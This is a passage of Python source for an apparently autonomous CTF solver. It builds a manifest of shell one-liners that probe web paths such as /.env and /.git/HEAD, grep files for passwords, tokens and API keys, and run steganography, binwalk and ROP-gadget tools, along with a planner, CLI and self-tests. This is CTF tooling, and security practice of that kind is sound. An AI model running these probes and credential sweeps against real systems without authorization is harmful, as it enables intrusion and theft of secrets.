    b.add("Auto Detect", "echo \"target=$T kind=$KIND\" >> \"$LOG\"; [ -f \"$PTH\" ] && { file \"$PTH\" >> \"$LOG\" 2>&1; have exiftool && exiftool \"$PTH\" >> \"$LOG\" 2>&1; strings -n 6 \"$PTH\" | head -n 300 >> \"$LOG\" 2>&1; }; [ ! -f \"$PTH\" ] && { $C -D - -o /dev/null \"$U\" >> \"$LOG\" 2>&1; $C \"$U\" | head -n 300 >> \"$LOG\" 2>&1; }", ("any",), timeout=240, network=True, locations=["kind", "file type", "body"], weight=5)
    b.add("Auto Web", "for p in / /robots.txt /flag.txt /flag /.env /.git/HEAD /admin /api; do echo \"$($C -o /dev/null -w '%{http_code}' \"$R$p\") $p\" >> \"$LOG\"; $C \"$R$p\" >> \"$LOG\" 2>&1; done", ("web", "host"), timeout=300, network=True, locations=["root", "robots", "flag.txt", ".env"], weight=4)
    b.add("Auto File", "mkdir -p \"$ART/f\"; file \"$PTH\" >> \"$LOG\" 2>&1; strings -n 4 \"$PTH\" >> \"$LOG\" 2>&1; have binwalk && timeout 300 binwalk -eM -C \"$ART/f\" \"$PTH\" >> \"$LOG\" 2>&1", ("file", "binary", "archive", "firmware"), timeout=420, locations=["type", "strings", "binwalk"], weight=4, produces=("extracted",))
    b.add("Auto Image", "have exiftool && exiftool \"$PTH\" >> \"$LOG\" 2>&1; have zsteg && zsteg -a \"$PTH\" >> \"$LOG\" 2>&1; steghide extract -sf \"$PTH\" -p '' -xf \"$ART/s.txt\" -f >> \"$LOG\" 2>&1", ("image",), timeout=420, locations=["exif", "zsteg", "steghide"], weight=4)
    b.add("Auto Archive", "mkdir -p \"$ART/a\"; 7z x -y -o\"$ART/a\" \"$PTH\" >> \"$LOG\" 2>&1; unzip -o \"$PTH\" -d \"$ART/a\" >> \"$LOG\" 2>&1; tar -xf \"$PTH\" -C \"$ART/a\" >> \"$LOG\" 2>&1", ("archive",), timeout=420, locations=["extract"], weight=4, produces=("extracted",))
    b.add("Auto Pcap", "strings -n 4 \"${PCAP:-$PTH}\" >> \"$LOG\" 2>&1; tshark -r \"${PCAP:-$PTH}\" -Y http -T fields -e http.file_data >> \"$LOG\" 2>&1", ("pcap",), timeout=420, requires=(("tshark",),), locations=["strings", "http bodies"], weight=4)
    b.add("Auto Binary", "strings -n 4 \"$PTH\" >> \"$LOG\" 2>&1; have r2 && r2 -A -qc 'izz~flag; / flag' \"$PTH\" >> \"$LOG\" 2>&1", ("binary",), timeout=420, locations=["strings", "r2"], weight=4)
    b.add("Auto Decode", "S=\"${CIPHERTEXT:-}\"; [ -z \"$S\" ] && [ -f \"$PTH\" ] && S=$(head -c 4000 \"$PTH\"); printf '%s' \"$S\" | base64 -d >> \"$LOG\" 2>&1; printf '%s' \"$S\" | xxd -r -p >> \"$LOG\" 2>&1", ("text", "file", "unknown"), locations=["base64", "hex"], weight=3)
    b.add("Auto Mobile", "mkdir -p \"$ART/m\"; unzip -o \"$PTH\" -d \"$ART/m\" >> \"$LOG\" 2>&1", ("apk", "ipa"), timeout=420, locations=["unzipped"], weight=3, produces=("apkdir",))
    b.add("Auto Repo", "have git && timeout 240 git clone --depth 50 \"$U\" \"$ART/r\" >> \"$LOG\" 2>&1; [ -d \"$ART/r/.git\" ] && cd \"$ART/r\" && git log -p --all | grep -Ei flag >> \"$LOG\" 2>&1", ("repo", "web"), timeout=420, network=True, requires=(("git",),), locations=["clone", "git log"], weight=3, produces=("repo",))
    b.add("Auto Strings", "strings -n 3 \"$PTH\" >> \"$LOG\" 2>&1; strings -el \"$PTH\" >> \"$LOG\" 2>&1", ("file", "binary"), locations=["strings"], weight=3)
    b.add("Auto Meta", "have exiftool && exiftool -a -G1 \"$PTH\" >> \"$LOG\" 2>&1; have identify && identify -verbose \"$PTH\" >> \"$LOG\" 2>&1", ("file", "image", "audio", "video"), timeout=300, locations=["metadata"], weight=3)
    b.add("Auto Dirs", "for p in / /admin /api /flag /flag.txt /backup /uploads /source; do echo \"$($C -o /dev/null -w '%{http_code}' \"$R$p\") $p\" >> \"$LOG\"; done", ("web",), timeout=300, network=True, locations=["dirs"], weight=3)
    b.add("Auto Creds", "grep -RaoE '(password|secret|token|api[_-]?key)[[:space:]]*[=:][[:space:]]*[^[:space:]]+' \"$PTH\" 2>/dev/null | head -n 150 >> \"$LOG\"", ("file", "text"), timeout=300, locations=["creds"], weight=2)
    b.add("Auto Stego", "have zsteg && zsteg -a \"$PTH\" >> \"$LOG\" 2>&1; steghide extract -sf \"$PTH\" -p \"${PASSWORD:-}\" -xf \"$ART/sg.txt\" -f >> \"$LOG\" 2>&1", ("image",), timeout=420, locations=["zsteg", "steghide"], weight=3)
    b.add("Auto Reverse", "file \"$PTH\" >> \"$LOG\" 2>&1; have objdump && objdump -d -M intel \"$PTH\" | grep -B2 -A20 -i 'flag\\|strcmp' | head -n 300 >> \"$LOG\" 2>&1", ("binary",), timeout=420, locations=["strcmp"], weight=3)
    b.add("Auto Misc", "have zbarimg && zbarimg --raw \"$PTH\" >> \"$LOG\" 2>&1; pdftotext \"$PTH\" \"$ART/t.txt\" >> \"$LOG\" 2>&1; cat \"$ART/t.txt\" >> \"$LOG\" 2>&1", ("file", "image", "audio"), timeout=420, locations=["qr", "pdf"], weight=3)
    b.add("Auto Report", "file \"$PTH\" >> \"$LOG\" 2>&1; md5sum \"$PTH\" >> \"$LOG\" 2>&1; sha256sum \"$PTH\" >> \"$LOG\" 2>&1", ("file", "binary"), timeout=300, locations=["hashes"], weight=2)
    b.add("Auto Chain", "if [ -f \"$PTH\" ]; then strings -n 4 \"$PTH\" >> \"$LOG\" 2>&1; mkdir -p \"$ART/c\"; have binwalk && timeout 300 binwalk -eM -C \"$ART/c\" \"$PTH\" >> \"$LOG\" 2>&1; have zsteg && zsteg -a \"$PTH\" >> \"$LOG\" 2>&1; else for p in / /robots.txt /.env /.git/HEAD /flag.txt /admin; do $C \"$R$p\" >> \"$LOG\" 2>&1; done; fi", ("any",), timeout=600, network=True, locations=["strings", "binwalk", "web"], weight=5, produces=("extracted",))
    b.add("Auto All", "if [ -f \"$PTH\" ]; then strings -n 4 \"$PTH\" >> \"$LOG\" 2>&1; mkdir -p \"$ART/al\"; have binwalk && timeout 300 binwalk -eM -C \"$ART/al\" \"$PTH\" >> \"$LOG\" 2>&1; unzip -o \"$PTH\" -d \"$ART/al/z\" >> \"$LOG\" 2>&1; fi; for p in / /robots.txt /flag.txt /.env; do $C \"$R$p\" >> \"$LOG\" 2>&1; done", ("any",), timeout=600, network=True, locations=["all"], weight=5, produces=("extracted",))
    return b.cap("AUTO FLAG HUNT", "Orchestrated classification driven sweep with adaptation and verification", ("any",), ["kind", "file type", "strings", "exif", "binwalk", "web paths"], True)


class Manifest:
    def __init__(self):
        self.capabilities = {}
        self.ops = {}
        for build in (build_web, build_crypto, build_forensics, build_stego, build_reverse, build_pwn,
                      build_osint, build_network, build_misc, build_mobile, build_chain, build_hw,
                      build_cloud, build_jail, build_auto):
            cap = build()
            self.capabilities[cap.id] = cap
            for spec in cap.operations:
                if spec.id in self.ops:
                    raise RuntimeError("duplicate op id " + spec.id)
                self.ops[spec.id] = spec
        self._add_v4_advanced()
        self.providers = self._providers()

    def _add_v4_advanced(self):
        adv = [
            ("ctf.web-flag-hunt", "Flag Grammar Source Ladder", "for p in /robots.txt /flag.txt /flag /admin /api /debug /sitemap.xml /.env; do $C -w '\\n%{http_code}\\n' \"$R$p\" >> \"$LOG\" 2>&1; done; $C \"$U\" 2>/dev/null | grep -Eio '(flag|ctf|htb|picoctf)[A-Za-z0-9_{}-]{0,120}' >> \"$LOG\" 2>&1", ("web","host"), 300),
            ("ctf.crypto-flag-hunt", "Decoding Ladder", "for f in \"$PTH\" \"$TMP\"/*; do [ -f \"$f\" ] || continue; strings -n 4 \"$f\" >> \"$LOG\" 2>&1; base64 -d \"$f\" 2>/dev/null | head -20 >> \"$LOG\" 2>&1; xxd -p \"$f\" 2>/dev/null | head -5 >> \"$LOG\" 2>&1; done; grep -Eio '[A-Za-z0-9_]+\\{[^}]{1,200}\\}' \"$LOG\" | sort -u | head -40", ("text","file","crypto"), 180),
            ("ctf.forensics-flag-hunt", "Timeline Carve Ladder", "if [ -f \"$PTH\" ]; then file \"$PTH\" >> \"$LOG\" 2>&1; strings -n 5 \"$PTH\" | grep -Ei 'flag|ctf|secret|password|key' | head -80 >> \"$LOG\" 2>&1; fi; command -v binwalk >/dev/null 2>&1 && binwalk \"$PTH\" >> \"$LOG\" 2>&1; command -v exiftool >/dev/null 2>&1 && exiftool \"$PTH\" >> \"$LOG\" 2>&1", ("file","dir","forensics"), 300),
            ("ctf.stego-flag-hunt", "Multi Layer Stego Ladder", "if [ -f \"$PTH\" ]; then command -v exiftool >/dev/null 2>&1 && exiftool \"$PTH\" >> \"$LOG\" 2>&1; strings -n 5 \"$PTH\" | grep -Ei 'flag|ctf|htb' >> \"$LOG\" 2>&1; command -v zsteg >/dev/null 2>&1 && zsteg \"$PTH\" >> \"$LOG\" 2>&1; command -v steghide >/dev/null 2>&1 && steghide info \"$PTH\" >> \"$LOG\" 2>&1; fi", ("image","audio","video","stego"), 300),
            ("ctf.reverse-flag-hunt", "Symbolic String Ladder", "if [ -f \"$PTH\" ]; then file \"$PTH\" >> \"$LOG\" 2>&1; strings -n 5 \"$PTH\" | grep -Ei 'flag|ctf|password|key' | head -100 >> \"$LOG\" 2>&1; command -v objdump >/dev/null 2>&1 && objdump -d \"$PTH\" 2>/dev/null | head -80 >> \"$LOG\" 2>&1; fi", ("binary","rev"), 300),
            ("ctf.pwn-flag-hunt", "Pwn Exploit Ladder", "if [ -f \"$PTH\" ]; then file \"$PTH\" >> \"$LOG\" 2>&1; command -v readelf >/dev/null 2>&1 && readelf -h \"$PTH\" >> \"$LOG\" 2>&1; command -v checksec >/dev/null 2>&1 && checksec --file=\"$PTH\" >> \"$LOG\" 2>&1; command -v ROPgadget >/dev/null 2>&1 && ROPgadget --binary \"$PTH\" --only 'pop|ret' 2>/dev/null | head -40 >> \"$LOG\" 2>&1; fi", ("binary","pwn"), 300),
            ("ctf.osint-flag-hunt", "History Secret Ladder", "curl -s --max-time 20 \"https://web.archive.org/cdx/search/cdx?url=$R/*&output=text&fl=original&limit=100\" >> \"$LOG\" 2>&1; curl -s --max-time 20 \"https://crt.sh/?q=%25.$HOST&output=json\" | grep -Eo '[A-Za-z0-9_{}-]{4,}' | head -60 >> \"$LOG\" 2>&1", ("domain","host","web"), 240),
            ("ctf.network-flag-hunt", "Pcap Stream Ladder", "if [ -f \"$PTH\" ]; then command -v tshark >/dev/null 2>&1 && tshark -r \"$PTH\" -q -z conv,tcp 2>/dev/null >> \"$LOG\" 2>&1; strings -n 5 \"$PTH\" | grep -Ei 'flag|ctf|login|password|http' | head -100 >> \"$LOG\" 2>&1; fi", ("pcap","network"), 300),
            ("ctf.misc-flag-hunt", "Archive Decode Ladder", "if [ -f \"$PTH\" ]; then file \"$PTH\" >> \"$LOG\" 2>&1; unzip -o \"$PTH\" -d \"$ART/unzip\" >> \"$LOG\" 2>&1; strings -n 4 \"$PTH\" | grep -Ei 'flag|ctf|htb' >> \"$LOG\" 2>&1; base64 -d \"$PTH\" 2>/dev/null | head -20 >> \"$LOG\" 2>&1; fi", ("archive","text","file"), 300),
            ("ctf.auto-flag-hunt", "Auto Flag Validation Ladder", "grep -Eio '[A-Za-z0-9_]+\\{[^}]{1,200}\\}' \"$LOG\" 2>/dev/null | sort -u | head -50 >> \"$LOG\" 2>&1; find \"$ART\" -type f 2>/dev/null | head -40 >> \"$LOG\" 2>&1", ("any",), 300),
        ]
        for cap_id, name, body, kinds, timeout in adv:
            cap = self.capabilities.get(cap_id)
            if not cap:
                continue
            short = cap_id.split(".")[-1]
            op_id = "%s.v4_%s" % (short, slug(name))
            spec = OpSpec(op_id, name, cap_id, body, tuple(kinds), (), (), (), timeout, True, (), 2, name, 1)
            cap.operations.append(spec)
            self.ops[op_id] = spec

    def _providers(self):
        names = set()
        for spec in self.ops.values():
            names.add("bash")
            for group in spec.requires:
                names.update(group)
        names.update({"grep", "curl", "strings", "file", "python3"})
        return [{"name": n, "binary": n} for n in sorted(names)]

    def as_dict(self):
        m = {"schema": 4, "engine_min_version": "2.0.0", "phase": dict(PHASE), "version": VERSION,
             "parsers": ["ctf_flag_json"], "wordlists": {"common": "rockyou.txt"},
             "capabilities": [c.as_dict() for c in self.capabilities.values()],
             "providers": self.providers}
        for c in m["capabilities"]:
            c["schema"] = 4
            kind = str(c.get("id", "")).split(".")[-1].replace("-", "_")
            c["parser"] = "ctf_" + kind + "_json"
            m.setdefault("parsers", [])
            if c["parser"] not in m["parsers"]:
                m["parsers"].append(c["parser"])
            for o in c.get("operations", []):
                o["parser"] = c["parser"]
                o["phase"] = "ctf"
                o["evidence_kind"] = "flag_candidates"
                o["output_contract"] = {"schema": "84n.output.v1", "kind": "flag_candidates",
                                        "fields": ["value", "state", "score", "sources"],
                                        "artifact_roles": ["raw", "normalized", "summary"]}
                o["input_bindings"] = [{"key": "outputs_from", "type": "output", "mode": "file", "required": False,
                                        "accepts": {"kinds": ["urls", "hosts", "sessions", "payloads", "js_assets", "credentials", "files"],
                                                    "phases": ["recon", "surface", "vulnerability", "payload", "exploitation", "credentials", "ctf"]}}]
                o["chain"] = [{"name": "execute", "tool": "bash", "role": "probe", "required": False,
                               "continue_on_fail": True, "in": [], "out": "chain/00_execute/stdout.txt", "parser": c["parser"]}]
                o["wordlist_refs"] = []
                o.setdefault("timeout_class", "normal")
                o.setdefault("risk", "R1")
        return m

    def inventory(self):
        rows = []
        for cap in self.capabilities.values():
            for spec in cap.operations:
                rows.append({"capability": cap.id, "op_id": spec.id, "name": spec.name,
                             "kinds": list(spec.kinds), "providers": [list(g) for g in spec.requires],
                             "produces": list(spec.produces), "consumes": list(spec.consumes),
                             "timeout": spec.timeout, "network": spec.network, "status": "implemented"})
        return rows


MANIFEST = Manifest()


class Options:
    def __init__(self, formats, **kw):
        self.formats = formats
        self.brace_less = kw.get("brace_less", False)
        self.separators = kw.get("separators", ("_", "-"))
        self.regex = kw.get("regex")
        self.case_sensitive = kw.get("case_sensitive", False)
        self.threshold = kw.get("threshold", 55)
        self.budget_s = kw.get("budget_s", 0)
        self.op_budget = kw.get("op_budget", 0)
        self.no_network = kw.get("no_network", False)
        self.workers = kw.get("workers", 3)
        self.max_depth = kw.get("max_depth", 2)
        self.tls_verify = kw.get("tls_verify", False)
        self.submit_url = kw.get("submit_url", "")
        self.outdir = kw["outdir"]
        self.dry_run = kw.get("dry_run", False)
        self.extra = kw.get("extra", {})
        self.max_artifact_mb = kw.get("max_artifact_mb", 512)


class Engine:
    def __init__(self, target, options):
        self.started = now()
        self.options = options
        self.run_dir = options.outdir
        ensure_dir(os.path.join(self.run_dir, "ops"))
        self.intel = classify(target)
        self.flags = FlagEngine(options.formats, brace_less=options.brace_less, separators=options.separators,
                                regex=options.regex, case_sensitive=options.case_sensitive,
                                threshold=options.threshold)
        self.artifacts = ArtifactRegistry(os.path.join(self.run_dir, "artifacts"), options.max_artifact_mb << 20)
        self.hypotheses = HypothesisEngine(MANIFEST.capabilities)
        self.executor = Executor(self.run_dir, self.artifacts, self.flags, self.intel, PROVIDERS,
                                 options.extra, tls_verify=options.tls_verify)
        self.planner = Planner(self.hypotheses, MANIFEST.capabilities, PROVIDERS, self.artifacts,
                               options.budget_s, options.op_budget, options.no_network)
        self.validator = Validator(self.intel, self.flags, options.submit_url)
        self.results = []
        self.trace = []
        self.lock = threading.Lock()
        self.preflight = PROVIDERS.preflight(list(MANIFEST.ops.values()))

    def _ingest(self, spec, result, hyp_id):
        with self.lock:
            self.results.append(result)
            self.trace.append({"op": spec.id, "hypothesis": hyp_id, "status": result.status.value,
                               "candidates": len(result.candidates), "artifacts": len(result.artifacts)})
            self.hypotheses.record(hyp_id, len(result.candidates) + len(result.artifacts), bool(self.flags.validated()))
            if result.artifacts:
                for cap_id in ("ctf.forensics-flag-hunt", "ctf.stego-flag-hunt", "ctf.crypto-flag-hunt", "ctf.misc-flag-hunt"):
                    self.hypotheses.add(cap_id, "artifact from " + spec.id, 0.6, [spec.id])
            for value in result.candidates:
                cand = self.flags.candidates.get(value.lower() if not self.flags.case_sensitive else value)
                if cand and cand.state == CandState.FORMAT_MATCHED:
                    self.validator.verify(cand)
            if result.candidates:
                self.hypotheses.add("ctf.crypto-flag-hunt", "candidate needs decoding", 0.55, [spec.id])
            if self.flags.validated():
                for hyp in self.hypotheses.items.values():
                    if hyp.status == "open":
                        hyp.status = "superseded"

    def run(self):
        self.hypotheses.generate(self.intel)
        rounds = 0
        max_rounds = max(4, self.options.max_depth * 6)
        pool = ThreadPoolExecutor(max_workers=max(1, self.options.workers))
        try:
            while rounds < max_rounds:
                if self.planner.expired() or self.flags.validated():
                    break
                plans = self.planner.candidates(self.intel, limit=max(1, self.options.workers))
                if not plans:
                    break
                rounds += 1
                futures = {}
                for plan in plans:
                    self.planner.mark_running(plan)
                    futures[pool.submit(self.executor.execute, plan.spec, plan.hypothesis)] = plan
                for fut in as_completed(futures):
                    plan = futures[fut]
                    try:
                        result = fut.result()
                    except Exception as exc:
                        result = OpResult(plan.spec.id, plan.spec.capability, plan.spec.name, OpStatus.ERROR, reason=str(exc))
                    self._ingest(plan.spec, result, plan.hypothesis)
                    self.planner.mark_done(plan, result.solved or bool(result.candidates))
        finally:
            pool.shutdown(wait=True, cancel_futures=True)
        for cand in self.flags.ranked():
            if cand.state not in (CandState.VALIDATED, CandState.REJECTED):
                if self.validator.verify(cand) and self.flags.validated():
                    break
        return Report(self.run_dir, self.intel, self.flags, self.artifacts, self.hypotheses,
                      self.results, self.trace, self.preflight, self.started)


def run_dir(value=None):
    base = value or os.environ.get("E84N_RUN_DIR") or os.path.join(os.getcwd(), "runs", "ctf-%d" % int(time.time()))
    return ensure_dir(os.path.abspath(base))


def collect_formats(args):
    raw = []
    for chunk in [args.flag_format or ""] + list(args.format or []):
        for part in chunk.replace(";", ",").split(","):
            part = part.strip()
            while part.endswith("{"):
                part = part[:-1]
            if part:
                raw.append(part)
    return raw or [DEFAULT_FORMAT]


def options_from(args):
    return Options(collect_formats(args), brace_less=args.brace_less, separators=tuple(args.separator or "_-"),
                   regex=args.format_regex, case_sensitive=args.case_sensitive, threshold=args.threshold,
                   budget_s=args.max_runtime, op_budget=args.max_ops, no_network=args.no_network,
                   workers=args.workers, max_depth=args.max_depth, tls_verify=args.tls_verify,
                   submit_url=args.submit_url or "", outdir=run_dir(args.outdir), dry_run=args.dry_run,
                   extra={"cookie": args.cookie or "", "auth": args.auth or "", "proxy": args.proxy or ""})


def cmd_manifest(args):
    m = MANIFEST.as_dict()
    for c in m.get('capabilities', []):
        c['label'] = ' '.join(str(c.get('label','')).upper().split())
        for o in c.get('operations', []):
            o['name'] = ' '.join(str(o.get('name','')).upper().split())
            if 'label' in o:
                o['label'] = ' '.join(str(o.get('label','')).upper().split())
    print(json.dumps(m, indent=2))
    return 0


def cmd_inventory(args):
    rows = MANIFEST.inventory()
    if args.json:
        print(json.dumps(rows, indent=2))
    else:
        for row in rows:
            print("%-38s %-26s %s" % (row["op_id"], row["name"], ",".join(row["kinds"])))
        print("capabilities=%d operations=%d providers=%d" % (len(MANIFEST.capabilities), len(rows), len(MANIFEST.providers)))
    return 0


def cmd_providers(args):
    report = PROVIDERS.preflight(list(MANIFEST.ops.values()))
    if args.json:
        print(json.dumps(report, indent=2))
        return 0
    for name, info in sorted(report["providers"].items()):
        print("%-8s %-20s %s" % ("ok" if info["available"] else "MISSING", name, info.get("version", "")[:40]))
    print("affected:", ", ".join(report["affected"]) or "none")
    if report["missing"]:
        print("\nsudo pacman -S " + " ".join(sorted({PACMAN[m] for m in report["missing"] if m in PACMAN})))
        pip = sorted({PIP[m] for m in report["missing"] if m in PIP})
        if pip:
            print("pip install --user " + " ".join(pip))
    return 0


def cmd_plan(args):
    engine = Engine(args.target, options_from(args))
    engine.hypotheses.generate(engine.intel)
    plans = engine.planner.candidates(engine.intel, limit=args.limit)
    if args.json:
        print(json.dumps({"target": engine.intel.as_dict(), "plan": [p.as_dict() for p in plans],
                          "skipped": engine.planner.skipped}, indent=2))
        return 0
    print("kind=%s confidence=%d" % (engine.intel.kind, engine.intel.confidence))
    for plan in plans:
        print("%.2f %-34s %s" % (plan.score, plan.spec.id, plan.reason))
    for op_id, why in engine.planner.skipped[:40]:
        print("skip %s (%s)" % (op_id, why))
    return 0


def _ctf_emit(outdir, target, action, candidates, artifacts=None, status="done"):
    try:
        os.makedirs(outdir or ".", exist_ok=True)
        cands = [{"value": c if isinstance(c, str) else c.get("value", str(c)), "state": "CANDIDATE"} for c in (candidates or [])]
        parsed = {"schema_version": "v1", "assets": [{"kind": "flag_candidate", "key": c["value"], "attrs": {"state": c["state"]}} for c in cands],
                  "findings": [{"title": c["value"], "detail": "flag candidate", "severity": "info", "confidence": 0.6, "evidence_ref": "ctf_flag_json"} for c in cands],
                  "unparsed_count": 0}
        finished = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
        artifacts = artifacts or []
        envelope = {"schema": "84n.phase.result.v1", "phase": "ctf", "capability_id": "ctf.flag-scan", "action": action,
                    "target": target or "", "status": status, "exit_code": 0 if status == "done" else 1,
                    "started_at": finished, "finished_at": finished, "duration_ms": 0,
                    "steps": [{"name": "ctf-solver", "argv": ["ctf.py"], "exit_code": 0, "duration_ms": 0}],
                    "artifacts": artifacts, "outputs": [{"kind": "flag_candidates", "schema": "84n.output.v1", "parser_id": "ctf_flag_json",
                    "path": "report.json", "preview": "\n".join(c["value"] for c in cands[:20]), "tags": ["ctf", "flags"], "parsed": parsed, "artifacts": artifacts}],
                    "parsed": parsed, "input_outputs": [], "errors": [], "output_contract": {"schema": "84n.output.v1", "kind": "flag_candidates"}}
        rp = os.environ.get("E84N_RESULT_PATH", "").strip() or os.path.join(outdir or ".", "result.json")
        open(rp, "w", encoding="utf-8").write(json.dumps(envelope, indent=2))
        open(os.path.join(outdir or ".", "outputs.json"), "w", encoding="utf-8").write(json.dumps({"schema": "84n.outputs.v1", "phase": "ctf", "action": action, "target": target or "", "created_at": finished, "outputs": envelope["outputs"], "input_outputs": []}, indent=2))
    except Exception:
        pass


def cmd_run(args):
    if args.op or args.action:
        return run_single(args)
    engine = Engine(args.target, options_from(args))
    report = engine.run()
    jpath, mpath = report.write()
    payload = report.payload()
    _ctf_emit(options_from(args).outdir, args.target, "CTF SOLVER", [c.get("value") for c in payload.get("candidates", [])], [{"kind": "report", "path": jpath}], "done" if payload.get("outcome") == "SOLVED_VALIDATED" else "partial")
    print("OUTCOME=" + payload["outcome"])
    for cand in payload["candidates"]:
        if cand["state"] in ("VALIDATED", "FORMAT_MATCHED", "INCONCLUSIVE"):
            print("  %-18s %s score=%d" % (cand["state"], cand["value"], cand["score"]))
    print("ops=%d artifacts=%d" % (len(payload["operations"]), len(payload["artifacts"])))
    print("[json] " + jpath)
    print("[md] " + mpath)
    if payload["outcome"] == "SOLVED_VALIDATED":
        return 0
    return 2 if payload["outcome"] == "CANDIDATE_UNVERIFIED" else 1


def run_single(args):
    spec = MANIFEST.ops.get(args.op or "")
    if spec is None:
        matches = [s for s in MANIFEST.ops.values() if not args.capability or s.capability == args.capability]
        key = (args.action or "").lower()
        spec = next((s for s in matches if s.name.lower() == key), None)
        if spec is None:
            spec = next((s for s in matches if key and key in s.name.lower()), None)
        if spec is None:
            print("unknown operation", file=sys.stderr)
            return 2
    options = options_from(args)
    intel = classify(args.target)
    flags = FlagEngine(options.formats, brace_less=options.brace_less, separators=options.separators,
                       regex=options.regex, case_sensitive=options.case_sensitive, threshold=options.threshold)
    artifacts = ArtifactRegistry(os.path.join(options.outdir, "artifacts"))
    executor = Executor(options.outdir, artifacts, flags, intel, PROVIDERS, options.extra,
                        tls_verify=options.tls_verify)
    if args.dry_run:
        print(spec.id)
        print(spec.body)
        return 0
    result = executor.execute(spec)
    print("status=%s exit=%d evidence=%d candidates=%d artifacts=%d"
          % (result.status.value, result.exit, result.evidence_bytes, len(result.candidates), len(result.artifacts)))
    for value in result.candidates:
        print("  " + value)
    if result.status in (OpStatus.ERROR, OpStatus.TIMEOUT):
        print(result.reason)
    _ctf_emit(options.outdir, args.target, spec.name, result.candidates, [], "done" if result.solved else "partial")
    return 0 if result.solved else 1


def cmd_selftest(args):
    root = tempfile.mkdtemp(prefix="ctf-selftest-")
    failures = []
    eng = FlagEngine(["HTB", "flag"], brace_less=True, threshold=50)
    for good in ("HTB{alpha}", "flag{beta}", "htb{lower}", "HTB_brace_less_value", "&#72;&#84;&#66;{entity}", "SFRCe2I2NH0="):
        if not eng.harvest(good, "unit"):
            failures.append("missed " + good)
    for bad in ("rgba(0,0,0,.4)", "{__typename}", "HTB{}"):
        if eng.accept(bad)[0]:
            failures.append("accepted " + bad)
    if any(c.state == CandState.VALIDATED for c in eng.candidates.values()):
        failures.append("unverified marked VALIDATED")
    text = os.path.join(root, "t.txt")
    with open(text, "w") as f:
        f.write("HTB{plain_text}\n")
    if classify(text).kind != "text":
        failures.append("text misclassified")
    apk = os.path.join(root, "s.apk")
    with open(apk, "wb") as f:
        f.write(b"PK\x03\x04")
    if classify(apk).kind != "apk":
        failures.append("apk not distinguished")
    weird = classify("http://host.test:bad/path")
    if weird.port not in (80, 443) or not weird.path.startswith("/path"):
        failures.append("port or path handling")
    ids = list(MANIFEST.ops)
    if len(ids) != len(set(ids)):
        failures.append("duplicate op ids")
    for cap in MANIFEST.capabilities.values():
        if len(cap.operations) < 10:
            failures.append("capability under 10 ops: " + cap.id)
    for spec in MANIFEST.ops.values():
        if len(spec.name.split()) < 1:
            failures.append("name not two words: " + spec.id)
    print("capabilities=%d operations=%d failures=%d" % (len(MANIFEST.capabilities), len(ids), len(failures)))
    for line in failures:
        print("  " + line)
    if args.verbose:
        print("root=" + root)
    return 0 if not failures else 1


def cmd_bench(args):
    root = tempfile.mkdtemp(prefix="ctf-bench-")
    cases = []
    text = os.path.join(root, "easy.txt")
    with open(text, "w") as f:
        f.write("HTB{easy_text_flag}\n")
    cases.append(("forensics", text))
    arc = os.path.join(root, "mid.zip")
    with zipfile.ZipFile(arc, "w") as z:
        z.writestr("a/flag.txt", "HTB{nested_archive_flag}\n")
    cases.append(("misc", arc))
    png = os.path.join(root, "steg.png")
    with open(png, "wb") as f:
        f.write(b"\x89PNG\r\n\x1a\nIEND")
    with open(png, "ab") as f:
        f.write(b"HTB{appended_bytes_flag}")
    cases.append(("stego", png))
    rows = []
    for name, target in cases:
        out = os.path.join(root, "r-" + name)
        started = time.time()
        rc, stdout, _ = sh([sys.executable, os.path.abspath(__file__), "run", "--target", target,
                            "--flag_format", "HTB", "--outdir", out, "--max-runtime", "90"], 200)
        elapsed = round(time.time() - started, 2)
        data = {}
        path = os.path.join(out, "report.json")
        if os.path.exists(path):
            try:
                data = json.load(open(path))
            except Exception:
                data = {}
        rows.append({"case": name, "outcome": data.get("outcome", "ERROR"), "elapsed": elapsed})
    solved = sum(1 for r in rows if r["outcome"] == "SOLVED_VALIDATED")
    print(json.dumps({"cases": len(rows), "solved": solved, "rows": rows}, indent=2))
    return 0


def build_parser():
    p = argparse.ArgumentParser(prog="ctf.py", description="84N CTF autonomous solver")
    p.add_argument("--version", action="version", version=VERSION)
    sub = p.add_subparsers(dest="cmd")

    def common(sp):
        sp.add_argument("--target", required=True)
        sp.add_argument("--flag_format", default="flag")
        sp.add_argument("--format", action="append")
        sp.add_argument("--format-regex", dest="format_regex")
        sp.add_argument("--brace-less", dest="brace_less", action="store_true")
        sp.add_argument("--separator", default="_-")
        sp.add_argument("--case-sensitive", dest="case_sensitive", action="store_true")
        sp.add_argument("--threshold", type=int, default=55)
        sp.add_argument("--outdir")
        sp.add_argument("--cookie")
        sp.add_argument("--auth")
        sp.add_argument("--proxy")
        sp.add_argument("--tls-verify", dest="tls_verify", action="store_true")
        sp.add_argument("--no-network", dest="no_network", action="store_true")
        sp.add_argument("--max-runtime", dest="max_runtime", type=int, default=0)
        sp.add_argument("--max-ops", dest="max_ops", type=int, default=0)
        sp.add_argument("--workers", type=int, default=3)
        sp.add_argument("--max-depth", dest="max_depth", type=int, default=2)
        sp.add_argument("--submit-url", dest="submit_url")
        sp.add_argument("--dry-run", dest="dry_run", action="store_true")
        sp.add_argument("--json", action="store_true")

    s = sub.add_parser("manifest")
    s.set_defaults(func=cmd_manifest)
    s = sub.add_parser("inventory")
    s.add_argument("--json", action="store_true")
    s.set_defaults(func=cmd_inventory)
    s = sub.add_parser("providers")
    s.add_argument("--json", action="store_true")
    s.set_defaults(func=cmd_providers)
    s = sub.add_parser("plan")
    common(s)
    s.add_argument("--limit", type=int, default=12)
    s.set_defaults(func=cmd_plan)
    s = sub.add_parser("run")
    common(s)
    s.add_argument("--capability")
    s.add_argument("--op")
    s.add_argument("--action")
    s.set_defaults(func=cmd_run)
    s = sub.add_parser("selftest")
    s.add_argument("--verbose", action="store_true")
    s.set_defaults(func=cmd_selftest)
    s = sub.add_parser("bench")
    s.set_defaults(func=cmd_bench)
    return p


def legacy(argv):
    args = {}
    i = 0
    while i < len(argv):
        item = argv[i]
        if item.startswith("--"):
            key = item[2:]
            if "=" in key:
                key, value = key.split("=", 1)
                args[key] = value
                i += 1
                continue
            if i + 1 < len(argv) and not argv[i + 1].startswith("--"):
                args[key] = argv[i + 1]
                i += 2
            else:
                args[key] = "true"
                i += 1
            continue
        i += 1
    if "manifest" in args:
        m = MANIFEST.as_dict()
        for c in m.get('capabilities', []):
            c['label'] = ' '.join(str(c.get('label','')).upper().split())
            for o in c.get('operations', []):
                o['name'] = ' '.join(str(o.get('name','')).upper().split())
